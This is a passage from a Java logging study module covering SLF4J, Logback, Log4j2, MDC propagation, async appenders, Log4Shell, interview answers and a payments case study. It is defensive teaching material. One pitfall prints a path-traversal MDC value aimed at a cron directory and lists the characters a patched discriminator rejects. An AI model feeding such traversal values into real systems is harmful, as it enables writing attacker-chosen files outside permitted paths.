**Why the stack walk is unavoidable.** There is no cheap JVM lookup for "which line called this method"; the frame information only exists on the live stack, so recovering it means capturing and walking that stack. That is the identical mechanism behind `fillInStackTrace()` discussed next — which is why "caller data is expensive" and "exceptions are expensive in hot loops" are the same fact wearing two hats.

Constructing any `Throwable` invokes `fillInStackTrace()`, which walks and captures every frame on the call stack — a cost that scales with stack depth and is paid whether or not the exception is ever logged or even thrown. This is the same reason "exceptions for control flow" is a classic performance anti-pattern in hot loops. For logging specifically, always pass the full `Throwable` to the dedicated overload (`log.error("charge failed", ex)`) rather than logging only `ex.getMessage()` — the message-only form is marginally cheaper but discards the stack trace, which is usually the only clue to *where* the failure occurred.

---

## 7. Real-World Examples

- **Log4Shell / Minecraft Java Edition** — the most widely reported real-world exploitation vector: a chat message containing a JNDI lookup string triggered remote code execution on unpatched Minecraft servers, illustrating how a logging library flaw becomes a client-facing exploit chain.
- **Spring Boot's default backend** — `spring-boot-starter-logging` pulls in Logback by default; switching to Log4j2 is an officially documented one-line change (exclude the default starter, add `spring-boot-starter-log4j2`), demonstrating the facade contract working as designed.
- **Elastic (ELK) and Grafana Labs (Loki)** — the two dominant log-aggregation ecosystems in the industry; ELK favors rich full-text + structured search, Loki favors cheap label-based indexing that only parses log bodies at query time.
- **Google Cloud Logging's structured JSON convention** — reserved fields like `severity` and `logging.googleapis.com/trace` let Cloud Logging automatically correlate a log line with its originating distributed trace, the same correlation problem MDC solves at the application level.
- **OpenTelemetry's log data model** — standardizes `trace_id`/`span_id` fields on every log record specifically so logs, traces, and metrics can be joined across service boundaries regardless of which backend produced them.

---

## 8. Tradeoffs

| Combination | Strengths | Weaknesses |
|-------------|-----------|------------|
| SLF4J + Logback | Native SLF4J implementation (zero adapter hop), mature rolling/async appenders, Spring Boot default | Its async model can bottleneck before Log4j2's Async Loggers do at extreme throughput |
| SLF4J + Log4j2 | Async Loggers (Disruptor) for the highest throughput, rich plugin system, garbage-free mode available | Extra adapter hop through `log4j-slf4j2-impl`; larger configuration surface; the origin of Log4Shell |
| java.util.logging (JUL) directly | Zero extra dependency — bundled in the JDK | Verbose API, weaker appender/encoder ecosystem; most libraries route away from it via a bridge |
| Log4j 1.x | None (historical only) | EOL since 2015, unpatched CVEs; must not be used in new code |

| Aspect | Synchronous appender | Async appender / Async Logger |
|--------|----------------------|-------------------------------|
| Request-thread latency | Full I/O cost paid inline | Near-zero — event handed to a queue/ring buffer |
| Durability | Every line durable before the call returns | Small window of loss on crash or full queue |
| Throughput ceiling | Bound by I/O device speed | Bound by CPU + queue capacity — far higher |
| Failure mode | Caller blocks/propagates on I/O failure | Silent drop if `neverBlock`/`discardingThreshold` fire, unless monitored |

| Context mechanism | How context travels | Thread-pool / async safe? |
|--------------------|---------------------|----------------------------|
| MDC (`ThreadLocal`) | Attached to the `Thread` object | No — needs manual capture/restore or a `TaskDecorator` |
| Manual parameter passing | Explicit method arguments | Yes, but invasive and verbose |
| Reactor `Context` | Immutable, rides the reactive subscription | Yes, natively across operators |
| `ScopedValue` (JEP 506, final in Java 25) | Structured, immutable, scoped to a call tree | Yes — composes with `StructuredTaskScope` |

| Aspect | Plaintext (PatternLayout) | JSON (Logstash/ECS encoder) |
|--------|---------------------------|------------------------------|
| Human readability, local dev | High | Low without a viewer |
| Machine parseability at scale | Fragile regex/grok parsing | Native field extraction |
| Aggregator query performance | Poor for structured queries | Fast, index-backed field queries |

---

## 9. When to Use / When NOT to Use

**Use the SLF4J facade** always, in every library and application — never bind application code directly to `ch.qos.logback.*` or `org.apache.logging.log4j.core.*`.

**Use Logback** as the default choice for most services — mature, simple to operate, and the Spring Boot default.

**Use Log4j2 Async Loggers** when a service needs maximum sustained throughput or a garbage-free logging path under heavy GC pressure.

**Use `java.util.logging` directly** only rarely — a dependency-free library with zero tolerance for extra jars, or unavoidable legacy integration.

**Do NOT** log at DEBUG/TRACE inside a tight per-record loop processing millions of rows without a level guard — even a disabled check has branch and argument-evaluation cost at extreme scale.

**Do NOT** use a synchronous file or network appender on the request-handling thread of a latency-sensitive service.

**Do NOT** log full request/response bodies, `Authorization`/`Cookie` headers, card numbers, SSNs, or raw exception messages that might embed a secret (a database connection string inside a caught exception is a classic leak).

**Do NOT** rely on `e.getMessage()` alone when logging an exception — the stack trace is frequently the only real clue to root cause.

---

## 10. Common Pitfalls

### War Story: Log4Shell Incident Response

A mid-size SaaS company's security team received the public Log4Shell disclosure on a Friday afternoon (December 10, 2021). Their first scan found `log4j-core` on the classpath of 40+ services — some direct, most **transitive**, pulled in by frameworks and internal libraries nobody remembered added them. The immediate action, applied within hours across the fleet, was the zero-redeploy mitigation: setting `-Dlog4j2.formatMsgNoLookups=true` as a JVM flag via the deployment platform's environment-variable override, buying time without waiting for a build pipeline. Over the following week, every service was rebuilt against a Log4j2 release past the whole CVE cluster, and — critically — the team added a permanent CI gate (an OWASP Dependency-Check / Snyk scan failing the build on any known-CVE dependency, direct or transitive) so the NEXT ecosystem-wide CVE would be caught by automation, not by a Friday-afternoon fire drill. **Fix, generalized**: patch to the fixed version, not just the mitigation flag (2.15.0's fix was later found incomplete — CVE-2021-45046); treat "what's in my transitive dependency tree" as a continuously monitored question, not a one-time audit.

### Other Pitfalls

1. **Ignoring the "multiple SLF4J bindings" warning.** Two backends on the classpath means one config file is silently dead — editing `log4j2.xml` does nothing if SLF4J actually bound to Logback. **Fix**: exclude the unwanted backend's jar; treat the warning as a build failure, not noise.
2. **Additivity left at its default causing duplicate log lines.** A logger with its own appender AND `additivity="true"` (the default) also sends every event to `root`'s appenders, doubling output. **Fix**: `additivity="false"` on any logger with dedicated appenders.
3. **`discardingThreshold` silently dropping INFO-level evidence during an incident.** A payment-failure spike filled an `AsyncAppender`'s queue past 80%; Logback started dropping everything below WARN by design, which meant the INFO-level breadcrumbs engineers needed to reconstruct the failing request sequence were gone — only the bare ERROR lines survived. **Fix**: alert on appender queue depth (exposed via JMX/Micrometer) as its own signal, independent of application metrics, so a growing backlog is caught before it starts dropping events.
4. **Unbounded rolling file policy filling the disk.** Without `maxHistory`/`totalSizeCap` (Logback) or a `Delete` + `IfAccumulatedFileSize` action (Log4j2), a rolling appender keeps every rotated file forever until the volume hits 100% — which then causes failures in completely unrelated parts of the system (crash-looping processes, databases unable to extend a WAL file). **Fix**: always pair a rolling policy with an explicit retention cap and a disk-usage alert on the log volume.
5. **`log.error("failed", e.getMessage())` instead of `log.error("failed", e)`.** Passing only the message string discards the entire stack trace — SLF4J's last-argument-as-`Throwable` overload is what actually attaches it. **Fix**: always pass the `Throwable` itself as the final argument.
6. **`System.out.println` debug statements left in production code.** Bypasses the entire logging pipeline — no level control, no MDC context, no shipping to the aggregator, and it is synchronous by definition. **Fix**: lint rules or code review that reject raw `System.out`/`System.err` calls outside of tests and CLI entry points.
7. **MDC leaking a previous request's correlation ID into a reused pool thread** (see §5, §6) — the single most common "why does Kibana show the wrong requestId" bug in services that dispatch work to an `ExecutorService` without a capture/restore wrapper.
8. **An MDC value from user input that picks a `SiftingAppender` file path.** A `SiftingAppender` keyed on `tenantId` or `userId` builds each log file name from the MDC value, so a value such as `../../etc/cron.d/x` writes outside the log directory (CVE-2026-19880). Logback 1.6.3 (2026-08-14) stripped `/` and `\` from the value, which was not enough: `..`, variable references, and file-pattern characters still got through. Logback 1.6.5 (2026-09-30, CVE-2026-104721) makes `MDCBasedDiscriminator` reject any value that is empty, longer than 64 characters, contains `..`, or contains one of `/ \ $ { } [ ] ( ) | ? * + % , @`, and falls back to the discriminator's `DefaultValue`. **Fix**: upgrade to 1.6.5 or later, and map external identifiers to an allowlisted set before they reach the MDC key a `SiftingAppender` reads.
9. **A `logback.xml` with `<if condition="...">` blocks after an upgrade to 1.5.37 or 1.6.x.** Logback 1.5.37 (2026-06-26) removed Janino-evaluated conditionals after repeated CVEs in that path, so 1.5.37 and later no longer evaluate those blocks and the config must be migrated before the upgrade. **Fix**: rewrite each block as a `<condition>` element backed by a `PropertyCondition` implementation (available since 1.5.20), and run the config through a test that asserts the expected appenders are attached.

---

## 11. Technologies & Tools

| Tool / Library | Purpose | Notes |
|----------------|---------|-------|
| SLF4J | Logging facade/API | `slf4j-api` 2.0.x (Logback 1.6.0 moved to 2.0.18); code against this, never a concrete backend |
| Logback | Default SLF4J-native implementation | Spring Boot default; `logback-classic` + `logback-core`. 1.6.x is the stable line (1.6.5, 2026-09-30) and 1.5.x is legacy; 1.6.x targets SLF4J 2.0.x and runs on Java 11+ |
| Log4j2 | Alternative implementation | Async Loggers via LMAX Disruptor; plugin architecture; source of Log4Shell |
| java.util.logging (JUL) | JDK-bundled implementation | No extra dependency; weaker ecosystem; usually bridged away from |
| Log4j 1.x | Legacy implementation | EOL since 2015 — migrate away, do not use in new code |
| LMAX Disruptor | Lock-free ring buffer | Powers Log4j2 Async Loggers |
| logstash-logback-encoder | JSON encoder for Logback | Structured logging, ECS-compatible field sets |
| Log4j2 `JsonTemplateLayout` | JSON layout for Log4j2 | Built-in structured output, ECS/GELF templates |
| Filebeat / Fluent Bit / Promtail | Log shippers | Tail files, forward to an aggregator |
| ELK Stack (Elasticsearch, Logstash, Kibana) | Log aggregation + search | Classic centralized logging stack |
| Grafana Loki | Log aggregation | Lighter-weight, label-indexed alternative to ELK |
| OpenTelemetry Logs | Vendor-neutral log/trace correlation | `trace_id`/`span_id` fields tie logs to distributed traces |
| Micrometer `context-propagation` | Context bridging library | Bridges MDC/ThreadLocal with reactive/virtual-thread contexts |
| OWASP Dependency-Check / Snyk / Dependabot | Software composition analysis | Catches vulnerable transitive versions — the standard post-Log4Shell practice |
| OpenTelemetry Java agent (`opentelemetry-javaagent`) | 2.32.x | `-javaagent:opentelemetry-javaagent.jar`, auto-instruments libraries with no code change; auto-populates MDC with `trace_id`/`span_id`/`trace_flags` |
| `opentelemetry-logback-appender` | 2.32.x-alpha | Artifact `opentelemetry-logback-appender-1.0`. Forwards Logback events directly to the OpenTelemetry Log SDK over OTLP, bypassing local disk |
| `opentelemetry-log4j-appender` | 2.32.x-alpha | Artifact `opentelemetry-log4j-appender-2.17`. Same role for Log4j2 2.17+ |

### OpenTelemetry Beyond `trace_id`/`span_id` — Auto-Instrumentation and Log Appenders

The `OpenTelemetry Logs` row above and the correlation IDs taught by hand in §5-§6 are only half the story: `trace_id`/`span_id` fields don't write themselves into MDC, and shipping log records over OTLP is a genuinely different mechanism from writing structured JSON to a file.

**The Java agent auto-instruments logging correlation with zero code change.** Attaching `-javaagent:opentelemetry-javaagent.jar` at JVM startup — alongside `-Dotel.service.name=...` and an exporter endpoint — instruments dozens of common libraries automatically, and for logging specifically its built-in Logback/Log4j2 MDC instrumentation populates `trace_id`, `span_id`, and `trace_flags` into the MDC automatically whenever a span is active. The correlation pattern this module teaches by hand — a servlet filter calling `MDC.put("requestId", uuid)` — happens for the trace/span pair with no application code at all: a `PatternLayout` that already references `%X{trace_id}` starts populating the moment the agent is attached. The equivalent library-only modules (`opentelemetry-logback-mdc-1.0`, or `opentelemetry-log4j-context-data-2.17-autoconfigure` for Log4j2) provide the identical MDC injection for teams instrumenting manually via the SDK instead of attaching an agent.

**Two ways a log record can leave the process, and they are not the same design decision:**

| Path | Mechanism | Tradeoff |
|------|-----------|----------|
| Filebeat / Fluent Bit / OpenTelemetry Collector | Stdout plus collector, the default recommendation: the app writes JSON to stdout; a Filebeat/Fluent Bit sidecar or a collector `filelog` receiver tails and forwards it | Simplest; zero network dependency inside the app's own logging path; survives an OTLP endpoint outage because the collector retries independently of the application |
| opentelemetry-logback-appender / opentelemetry-log4j-appender | `opentelemetry-logback-appender-1.0` / `opentelemetry-log4j-appender-2.17` forwards each event straight to the OpenTelemetry Log SDK, which exports it over OTLP | Structured attributes and exact trace/span association at export time, at the cost of a network dependency sitting inside the logging path itself |

```xml
<!-- logback.xml: ship records directly over OTLP instead of only to a file -->
<appender name="OTEL" class="io.opentelemetry.instrumentation.logback.appender.v1_0.OpenTelemetryAppender">
    <captureMdcAttributes>*</captureMdcAttributes>
</appender>
<root level="INFO">
    <appender-ref ref="OTEL"/>
    <appender-ref ref="STDOUT"/>   <!-- keep a local sink too -->
</root>
```

**The trap worth naming: a network call in the logging path can turn a logging failure into an application failure.** An `OpenTelemetryAppender` that blocks on a slow or unreachable OTLP collector stalls whatever thread logged the line — exactly the failure mode async appenders (§6, §8) exist to prevent. What protects against it is the same discipline already applied to any other slow appender: wrap it in an `AsyncAppender`/Async Logger so the export happens on a background thread against a bounded queue with an explicit drop policy (`discardingThreshold`, `neverBlock`), rather than on the request thread. Even with that protection, the safe **default** for most services is still stdout-plus-collector: it has no network dependency in the application's own logging path at all, and the direct-OTLP appender is worth its added coupling only when a team specifically needs export-time structured attributes or trace linkage that stdout-plus-collector can't provide.

---

## 12. Interview Questions with Answers

**Q: What is Log4Shell (CVE-2021-44228) and why was it so severe?**
**Short:** Log4Shell let attacker-controlled log input trigger a JNDI lookup that executed remote code.

Log4Shell is a critical remote-code-execution flaw in Log4j2's message-lookup feature, scored CVSS 10.0, the maximum possible severity. Versions up to 2.14.1 interpolated `${jndi:...}` lookup syntax found inside a *logged message*, so logging attacker-controlled input (an HTTP header, a username) that contained that string triggered a JNDI lookup fetching and executing a remote Java class — full unauthenticated RCE. Its blast radius was enormous because Log4j2 is deeply transitive, bundled inside frameworks, app servers, and consumer products like Minecraft; the fix is patching past the whole CVE cluster (2.17.1 is the floor, the current 2.x line is the target), and the lasting lesson is continuous transitive-dependency scanning, not a one-time audit.

**Q: Why does MDC lose context in a thread pool?**
**Short:** MDC is a ThreadLocal, and reused pool threads carry their own stale or empty context, not the caller's.

MDC stores context in a `ThreadLocal` on the `Thread` object, and pooled worker threads are long-lived and reused, so they don't automatically have the submitting thread's context. A worker thread's own MDC map is whatever it had before this task started — empty if freshly created, or stale with a *previous, unrelated* task's values if reused — which is why logs show a missing or wrong correlation ID. The fix is to snapshot `MDC.getCopyOfContextMap()` on the submitting thread, restore it inside the task, and always clear it in a `finally` block, or automate this with a `TaskDecorator`/wrapping `Runnable`.

**Q: Why doesn't parameterized logging need an `isDebugEnabled()` guard, and when do you still need one?**
**Short:** Parameterized logging defers formatting until after the level check, so cheap arguments cost nothing.

Parameterized logging defers message formatting until after the level check, so `log.debug("user {} did {}", id, action)` never builds a string when DEBUG is disabled. Cheap, already-computed arguments cost nothing extra when the level is off. A guard (or a lazy `Supplier`) is still needed when an argument itself requires real computation — `log.debug("state={}", expensiveSerialize(obj))` — because Java evaluates method arguments before calling `log.debug()`, so `expensiveSerialize(obj)` runs regardless of level; wrap that call in `if (log.isDebugEnabled())`, use SLF4J 2.x's `atDebug().addArgument(supplier)`, or Log4j2's native `Supplier` overload.

**Q: What is the difference between a logging facade and a logging implementation?**
**Short:** SLF4J is the stable facade API; Logback, Log4j2, or JUL is the backend that actually writes output.

A facade (SLF4J) is the stable API application and library code call; an implementation (Logback, Log4j2, JUL) is the backend that actually formats and writes log output. Application code depends only on `org.slf4j.Logger`/`LoggerFactory`; the concrete backend is chosen entirely by which jar is on the runtime classpath plus its config file, so swapping backends should never require touching a call site. Libraries should depend on `slf4j-api` only, never on `logback-classic` or `log4j-core` directly, so the application — not the library — controls the final backend choice.

**Q: What does the "multiple SLF4J bindings" warning mean, and what happens if you ignore it?**
**Short:** It means multiple logging backends are on the classpath, and SLF4J binds to one non-deterministically.

It means two or more logging backends are present on the classpath simultaneously, and SLF4J can only bind to one of them. SLF4J logs a startup warning naming every provider it found and then picks one — via `ServiceLoader` ordering in modern SLF4J, which is not guaranteed stable across JVMs or classloaders. Ignoring it means the configuration file you're editing might not belong to the backend SLF4J actually loaded, producing "I changed the log level and nothing happened" confusion; the fix is always to exclude the unwanted backend's jar from the dependency tree.

**Q: What is logger additivity, and how can it cause duplicate log lines?**
**Short:** Additivity sends a logger's events up to its parent's appenders too, defaulting to true and duplicating lines.

Additivity means a logger's events propagate up to its parent logger's appenders in addition to its own, and it defaults to `true`. If a package-level logger has its own appender and additivity is left at the default, every event also flows up to `root`'s appenders — if root has a console/file appender too, each line is written twice. The fix is to set `additivity="false"` on any logger that has its own dedicated appenders, or to rely on additivity intentionally and only attach appenders at `root`.

**Q: What's the difference between `discardingThreshold` and `neverBlock` on Logback's `AsyncAppender`, and what do they trade off?**
**Short:** discardingThreshold drops low-priority events near capacity; neverBlock governs behavior once the queue is full.

`discardingThreshold` silently drops TRACE/DEBUG/INFO events once the queue is mostly full, while `neverBlock` decides what happens when it is completely full. The value is a count of free places, and the default is a fifth of `queueSize`, protecting the appender from falling further behind while always preserving WARN/ERROR; `neverBlock=false` (default) makes the calling thread block once the queue is 100% full — protecting against total data loss at the cost of latency — while `neverBlock=true` drops the incoming event instead, protecting latency at the cost of potentially losing WARN/ERROR events too. This is a deliberate latency-vs-durability choice a team must make explicitly.

**Q: How does Log4j2 achieve such high logging throughput with Async Loggers?**
**Short:** Log4j2's Async Loggers use the lock-free LMAX Disruptor ring buffer to publish events with a single CAS.

Log4j2's Async Loggers use the LMAX Disruptor, a lock-free ring buffer, so the calling thread publishes an event with a single CAS instead of taking a lock. A single background thread consumes events from the buffer in order and performs the actual formatting/I/O, while the caller returns immediately; Log4j2's own published benchmarks show Async Loggers sustaining throughput in the millions of messages per second on multi-core hardware, roughly an order of magnitude above a synchronous file appender doing a disk write per call. Two modes exist: "Mixed" (`<AsyncLogger>` tags on specific loggers) and "All Async" (`-Dlog4j2.contextSelector=...AsyncLoggerContextSelector`, routing every logger through the Disruptor).

**Q: Why is `includeCallerData`/caller-location capture expensive, and when should it be enabled?**
**Short:** Caller-location capture requires a stack walk that costs roughly 10 to 20 times a plain log call.

Capturing caller data (file, line number, method) requires generating a stack trace via a new `Throwable` and walking it, which costs roughly 10-20x more than a plain log call. The JVM has no cheap lookup for "which line called this method" — the only way to get it is a stack walk, which is real, measurable overhead multiplied across every log call, and in an async appender it forces synchronous work back onto the calling thread before the event can be enqueued. Leave it `false` in production and enable it only temporarily while actively debugging a specific issue.

**Q: How do you propagate MDC across a `CompletableFuture` or `ExecutorService` boundary?**
**Short:** Snapshot the MDC map on the submitting thread, restore it in the task, and clear it in a finally block.

Snapshot the MDC context map on the submitting thread with `MDC.getCopyOfContextMap()`, restore it inside the task, and clear it in a `finally` block before the pool thread is reused. Pass the captured map into the lambda given to `supplyAsync`/`submit`, call `MDC.setContextMap(context)` first inside the task, and always restore or clear in `finally` so the pool thread doesn't leak this task's context into the next unrelated one. Wrap this once as a reusable decorator (or Spring's `TaskDecorator` on `ThreadPoolTaskExecutor`) instead of repeating it at every call site.

**Q: Is Log4j 1.x vulnerable to Log4Shell, and is it safe to keep using?**
**Short:** Log4j 1.x lacks the Log4Shell JNDI flaw, but it is end-of-life with its own unpatched vulnerabilities.

Log4j 1.x is not vulnerable to the specific Log4Shell JNDI-lookup flaw because it never had that message-substitution feature, but it is not safe to keep using. It reached end-of-life in 2015 and has its own real, unpatched vulnerabilities (unsafe deserialization in components like `SocketServer`/`JMSAppender`, and a JDBCAppender RCE, CVE-2022-23305) that will never be fixed. "Not vulnerable to Log4Shell" is frequently misused as a reason to delay migration, when the correct action is to move to SLF4J + Logback/Log4j2 entirely.

**Q: What is structured (JSON) logging, and why do production teams adopt it?**
**Short:** Structured logging emits each line as machine-parseable JSON so aggregators can query fields natively.

Structured logging emits each log line as a machine-parseable object, typically JSON, with named fields instead of a free-text sentence. A plaintext line needs fragile regex/grok parsing to extract a value like an order ID at index time, while a JSON line with an `order_id` field lets the aggregator index it natively, enabling fast structured queries instead of full-text search. Teams typically standardize field names against a shared schema, most commonly Elastic Common Schema, so logs from different services can be joined and filtered consistently.

**Q: What should never appear in a log line, and how do you enforce that?**
**Short:** Logs must never contain secrets, full card numbers or CVVs, or unredacted personal data.

Logs must never contain secrets (passwords, API keys, tokens), full payment card numbers/CVVs, or unredacted personal data such as SSNs or full names paired with contact info. Treat every log statement as if it might be read by someone without access to the underlying system — support staff, a broadly-readable aggregator, or an attacker who compromises the log pipeline. Enforce this with masking utilities applied before a value reaches a log call, redaction filters at the appender layer as a second line of defense, and tests or static analysis that fail the build if a known-sensitive field name is passed directly into a log statement.

**Q: How do you choose between TRACE, DEBUG, INFO, WARN, and ERROR?**
**Short:** TRACE and DEBUG are for developers, INFO is normal operation, WARN is recoverable, ERROR needs attention.

Each level is a contract: TRACE/DEBUG are for developers, INFO is normal operation, WARN is a recoverable problem worth investigating, and ERROR needs attention. TRACE is fine-grained enough that it's rarely enabled anywhere; DEBUG should carry enough detail to diagnose a specific bug and is safe to enable per-package temporarily in production; INFO covers coarse lifecycle events; WARN flags something recoverable a human should eventually look at; ERROR pairs with an operation that failed and typically triggers an alert. A useful test: if a level, enabled for a week in production, would double the log storage bill without helping anyone answer a real question, it's the wrong level for that message.

**Q: What is the performance cost of generating a stack trace via `Throwable`, and why does it matter for logging?**
**Short:** Creating a Throwable walks the whole call stack, so its cost scales with stack depth, not with logging.

Creating a `Throwable` calls `fillInStackTrace()`, which walks and captures every frame on the call stack, and that cost scales with stack depth, not with whether the exception is ever logged. This is why using exceptions for ordinary control flow is a classic performance trap — a hot loop that constructs and throws/catches an exception per iteration pays the stack-capture cost every time. For logging, always pass the full `Throwable` via the dedicated overload (`log.error("failed", ex)`) rather than just `ex.getMessage()` — the message-only version is cheaper but discards the stack trace, usually the only clue to where a failure occurred.

**Q: When would you choose a synchronous appender over an asynchronous one?**
**Short:** Choose synchronous appenders when durability matters more than latency, such as audit or compliance logs.

Choose synchronous appenders when durability matters more than latency — low-volume batch jobs, audit trails, or compliance logs that must survive a crash. An async appender hands events to a queue and returns immediately, which is right for a request-handling thread in a high-throughput service, but it introduces a bounded window where a crash loses events still sitting in the queue. A nightly reconciliation job processing a fixed, modest volume of records usually has latency to spare and a much stronger requirement that every line reach disk, making synchronous writes the safer default there.

**Q: How does SLF4J locate its binding at runtime?**
**Short:** SLF4J uses ServiceLoader to discover any jar declaring an SLF4JServiceProvider entry.

SLF4J uses the standard Java `ServiceLoader` mechanism to discover any jar providing a `META-INF/services/org.slf4j.spi.SLF4JServiceProvider` entry, and binds to it at first `LoggerFactory` use. This is why the binding is a *packaging* decision, not a configuration one: no property, system flag, or config file selects the backend — only what is on the classpath does. With more than one candidate present, SLF4J emits the "multiple bindings" warning and picks one by `ServiceLoader` iteration order, which is not guaranteed stable across JVMs or classloaders, so the only reliable fix is to exclude the unwanted provider from the dependency tree.

**Q: How do you propagate correlation context into a reactive (Project Reactor / WebFlux) pipeline where there's no single owning thread?**
**Short:** Reactor replaces ThreadLocal MDC with an immutable Context that rides the subscription itself.

Reactor replaces `ThreadLocal`-based MDC with its own immutable `Context` object that rides along the reactive subscription rather than any particular thread. Because a single reactive chain can hop across many `Scheduler` threads, a `ThreadLocal` would need manual copying at every hop; `Context` is attached to the `Subscription` instead and bridged to MDC at logging time via `Hooks.enableAutomaticContextPropagation()` combined with the `micrometer-context-propagation` library. It's conceptually the same problem as the thread-pool MDC issue, solved by not depending on thread identity at all.

**Q: Walk through what's wrong with `log.debug("x=" + expensiveMethod())` and how to fix it.**
**Short:** That line unconditionally concatenates and calls expensiveMethod() even when DEBUG is disabled.

This line pays two costs on every single call regardless of whether DEBUG is enabled: the string concatenation itself, and executing `expensiveMethod()`. Java evaluates the full expression before calling `log.debug(...)`, so both happen unconditionally even if the message is discarded instantly. The fix has two independent parts: replace the concatenation with a parameterized placeholder (`log.debug("x={}", value)`) to defer formatting, and if `value` itself requires real computation, additionally guard the call with `if (log.isDebugEnabled())` or a lazy `Supplier` so the expensive computation is skipped too, not just its string conversion.

**Q: How do virtual threads and `ScopedValue` change the MDC-propagation problem?**
**Short:** Virtual threads alone don't fix MDC propagation; ScopedValue is the structured-concurrency-native answer.

Virtual threads don't eliminate the MDC problem by themselves — MDC is still `ThreadLocal`, and manual capture/restore doesn't scale to millions of short-lived virtual threads. The structured-concurrency-native answer is `ScopedValue` (JEP 506, final in Java 25): an immutable value bound for the dynamic extent of a call tree, typically a `StructuredTaskScope`, automatically visible to every child task spawned within that scope with no manual copying, and automatically unbound when the scope exits — composing correctly with fork-join-style structured concurrency in a way `ThreadLocal` copying never did. See [Structured Concurrency & Loom](../structured_concurrency_and_loom/structured_concurrency_and_loom.md).

**Q: What happens if a `RollingFileAppender`'s policy has no size/history cap?**
**Short:** Without a history or size cap, a rolling appender keeps every file forever until the disk fills.

Without `maxHistory` and a `totalSizeCap`, a rolling file appender keeps every rolled file forever, and the log directory grows until it fills the disk. A full disk on the host doesn't just stop logging — many systems fail loudly in unrelated ways once the volume hits 100% (crash-looping processes, other writes failing, a database unable to extend its WAL file), which has caused real outages where logging retention, not application logic, was the root cause. Always pair a rolling policy with an explicit retention cap and alert on log-volume disk usage independently of application metrics.

**Q: When would you choose a direct OTLP log appender over writing to stdout and letting a collector ship it?**
**Short:** Choose the OTLP appender for structured export-time trace linkage; default to stdout plus collector.

Choose the direct OTLP appender (`opentelemetry-logback-appender-1.0` / `opentelemetry-log4j-appender-2.17`) when the team specifically needs export-time structured attributes and exact trace/span association on every log record, and can commit to the operational discipline a network call in the logging path requires — wrapping it in an async appender with a bounded queue and an explicit drop policy so a stalled collector degrades to dropped events instead of blocked request threads. The safe default for most services is still stdout-plus-collector: write structured JSON to stdout and let a Filebeat/Fluent Bit sidecar or `filelog` receiver tail and forward it, because that path has zero network dependency inside the application's own logging code and survives an OTLP endpoint outage entirely, since the collector retries independently of the app. The direct appender earns its added coupling only when a concrete requirement makes stdout-plus-collector insufficient, not as a default choice.

---

## 13. Best Practices

1. **Always code to the SLF4J API** — never import a concrete Logback/Log4j2 class from application logic.
2. **Use parameterized `{}` placeholders** — never build log messages with string concatenation.
3. **Guard or lazily supply only when the argument itself is expensive** to construct, not for the formatting step, which parameterized logging already defers.
4. **Always `MDC.clear()` in a `finally` block**, and never dispatch to a thread pool without a capture/restore wrapper or `TaskDecorator`.
5. **Prefer async appenders/loggers** for latency-sensitive request-handling paths; reserve sync appenders for low-volume, durability-critical output.
6. **Cap every rolling file appender** with `maxHistory` + `totalSizeCap` (Logback) or a `Delete`/`IfAccumulatedFileSize` strategy (Log4j2).
7. **Ship JSON structured logs to your aggregator**; keep human-readable pattern layout for local development only.
8. **Never log secrets or PII** — add masking utilities and redaction filters, and test for regressions the same way you test any other security control.
9. **Continuously scan dependencies for known CVEs** (OWASP Dependency-Check, Snyk, Dependabot) — the lasting, organization-wide lesson of Log4Shell.
10. **Set `includeCallerData=false`** (or the Log4j2 equivalent) in production; enable it only while actively debugging.
11. **Correlate MDC/requestId fields with your distributed-tracing IDs** (`trace_id`/`span_id`) so logs and traces can be joined during an incident.
12. **Migrate Janino `<if>` conditionals in `logback.xml` to `<condition>`/`PropertyCondition` before moving to Logback 1.5.37 or 1.6.x**; those versions no longer support Janino expressions.

---

## 14. Case Study

### Designing the Logging Pipeline for a Payments Reconciliation Service

**Scenario.** PayFlow, a fictional mid-size payments company, runs a customer-facing Payment API (Spring Boot, ~500 RPS peak) and a nightly batch **Reconciliation Service** that re-verifies 2M transactions against a card-network settlement file using a fixed 16-thread pool. Every log line must carry a `requestId` (API) or `reconciliationBatchId` (batch) so Kibana can reconstruct one transaction's full story across services. Constraints: async logging must add well under 1ms overhead to the request thread; retention is 30 days hot in Elasticsearch, 1 year cold in object storage; and — a hard PCI-DSS requirement — no full card number or CVV may ever reach a log line.

```mermaid
flowchart LR
    classDef io      fill:#61afef,stroke:#2e86c1,color:#1a1a1a,font-weight:bold
    classDef frozen  fill:#c678dd,stroke:#9b59b6,color:#fff
    classDef train   fill:#98c379,stroke:#27ae60,color:#1a1a1a
    classDef mathOp  fill:#d19a66,stroke:#e67e22,color:#1a1a1a,font-weight:bold
    classDef lossN   fill:#e06c75,stroke:#c0392b,color:#fff,font-weight:bold
    classDef req     fill:#56b6c2,stroke:#0097a7,color:#1a1a1a
    classDef base    fill:#e5c07b,stroke:#f39c12,color:#1a1a1a

    payAPI["Payment API<br/>virtual threads"] --> payLog["logback-spring.xml<br/>JSON encoder LogstashEncoder<br/>AsyncAppender queueSize=512<br/>MDC: requestId per request"]
    reconBatch["Reconciliation batch<br/>16-thread pool"] --> reconLog["logback-spring.xml<br/>JSON encoder LogstashEncoder<br/>AsyncAppender queueSize=512<br/>MDC: reconciliationBatchId<br/>via MdcTaskDecorator"]
    payLog --> applog["logs/app.log<br/>JSON, rolling, capped"]
    reconLog --> applog
    applog --> filebeat["Filebeat"]
    filebeat --> kafka@{ icon: "logos:kafka", form: "square", label: "Kafka", pos: "b", h: 44 }
    kafka --> logstash["Logstash"]
    logstash --> elasticsearch@{ icon: "logos:elasticsearch", form: "square", label: "Elasticsearch", pos: "b", h: 44 }
    elasticsearch --> kibana["Kibana"]

    class payAPI,reconBatch io
    class payLog,reconLog mathOp
    class applog base
    class filebeat,logstash req
    class kibana train
```

**Redacting sensitive fields before they ever reach a log call:**

```java
final class LogSafe {
    private LogSafe() {}

    // Keep only the last 4 digits - defense in depth, applied at the call site,
    // never relying solely on a downstream filter to catch what should never arrive.
    static String maskPan(String pan) {
        if (pan == null || pan.length() < 4) return "****";
        return "*".repeat(pan.length() - 4) + pan.substring(pan.length() - 4);
    }
}

// Call site:
log.info("Settled txn {} pan={}", txn.id(), LogSafe.maskPan(txn.pan()));
```

**The reconciliation job's MDC bug and fix** (the same pattern as §6, applied to this scenario):

```java
// BROKEN - reconciliationBatchId is set on the scheduler thread, then lost the
// instant work is handed to the 16-thread pool
void runNightlyReconciliation(String batchId, List<Transaction> txns) {
    MDC.put("reconciliationBatchId", batchId);
    txns.forEach(t -> pool.submit(() -> {
        log.info("Reconciling txn {}", t.id());  // Kibana shows blank/wrong batchId
        reconcile(t);
    }));
}

